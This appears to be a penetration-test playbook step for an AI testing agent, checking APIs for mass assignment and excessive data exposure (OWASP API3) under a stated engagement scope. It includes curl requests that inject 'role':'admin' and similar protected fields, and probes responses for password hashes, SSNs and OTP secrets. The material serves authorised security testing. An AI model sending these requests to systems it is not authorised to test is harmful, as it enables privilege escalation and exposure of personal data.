---
name: API3 — Broken Object Property Level Authorization
item: API3
description: Mass assignment (write protected fields) and excessive data exposure (read hidden fields).
agents: [pensieve-tester]
pack: owasp-api-v4
---

## Tools

curl, jq

## Steps

All traffic via the engagement proxy; placeholder targets only; accounts from
the ACCOUNTS.md matrix (a plain `user`-role token `$TOKEN_A`).

```sh
export PROXY=http://127.0.0.1:8080

# 1. Mass assignment — inject protected fields the UI never sends into a write.
#    Then read the object back and check whether the field actually took.
curl -sS -x "$PROXY" -o ma.json -w 'write status=%{http_code}\n' \
  -X PATCH -H "Authorization: Bearer $TOKEN_A" -H 'Content-Type: application/json' \
  -d '{"email":"a@example.com","role":"admin","isVerified":true,"price":0}' \
  https://$TARGET/api/users/me
curl -sS -x "$PROXY" -H "Authorization: Bearer $TOKEN_A" \
  https://$TARGET/api/users/me | jq '{role,isVerified,price}'   # did any stick?

# 2. Excessive data exposure — inspect a normal read for fields the UI never shows
curl -sS -x "$PROXY" -H "Authorization: Bearer $TOKEN_A" \
  https://$TARGET/api/users/me -o me.json
jq 'keys' me.json          # full property set returned
jq '{password_hash, ssn, internal_id, otp_secret, salary}' me.json  # sensitive probe

# 3. Same exposure check on a collection/list endpoint (often leakier)
curl -sS -x "$PROXY" -H "Authorization: Bearer $TOKEN_A" \
  https://$TARGET/api/users -o users.json
jq '.[0] | keys' users.json
```

## Expected Evidence

Saved `ma.json` (write response) + the read-back showing whether the injected
property persisted; `me.json` / `users.json` with the `jq keys` output listing
every returned property and the sensitive-field probe result. A short table:
property → returned? → UI-visible? Each row cites an evidence-ledger id.

## Pass/Fail

FINDING if a mass-assigned protected field (`role`/`isVerified`/`price`) is
accepted and reflected on read-back, **or** a response returns a sensitive
property the UI never exposes (PII, password/OTP hash, internal id, salary).
PASS if protected fields are ignored/rejected on write and responses carry
only UI-visible properties. File per templates/FINDING.md.
